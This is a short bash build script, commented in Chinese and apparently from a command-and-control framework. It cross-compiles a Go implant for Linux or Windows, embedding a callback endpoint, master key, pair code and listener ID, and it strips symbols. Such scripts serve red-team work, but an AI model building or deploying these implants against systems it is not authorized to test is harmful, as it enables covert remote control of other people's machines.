#!/usr/bin/env bash
# 生成一个配置好的 C2 implant 二进制（可交叉编译）。
#
# 用法：
#   ./scripts/build-implant.sh <endpoint> <master_key_hex> <pair_code> <listener_id> [goos] [goarch] [output]
#
# 示例（创建 listener 后，用 API 返回的 master_key / pair_code）：
#   ./scripts/build-implant.sh http://10.0.0.5:8443 <64位hex> <paircode> 1 linux amd64 implant
#   ./scripts/build-implant.sh http://10.0.0.5:8443 <64位hex> <paircode> 1 windows amd64 implant.exe
#
# 不带 goos/goarch/output 时编译当前平台到 ./implant。
set -euo pipefail
cd "$(cd "$(dirname "$0")/.." && pwd)"

endpoint="${1:?用法见文件头}"
key="${2:?master key 必填}"
pair="${3:?pair code 必填}"
listener="${4:?listener id 必填}"
goos="${5:-$(go env GOOS)}"
goarch="${6:-$(go env GOARCH)}"
output="${7:-implant}"

if [ ${#key} -ne 64 ]; then
  echo "[x] master key 必须是 32 字节的 hex（64 字符）" >&2
  exit 1
fi

ldflags="-s -w -X 'main.endpoint=${endpoint}' -X 'main.keyHex=${key}' -X 'main.pairCode=${pair}' -X 'main.listenerID=${listener}'"
echo "[*] 编译 implant: ${goos}/${goarch} -> ${output}"
CGO_ENABLED=0 GOOS="$goos" GOARCH="$goarch" \
  go build -ldflags "$ldflags" -o "$output" ./cmd/implant
echo "[+] 完成: $(ls -lh "$output" | awk '{print $5}') $output"
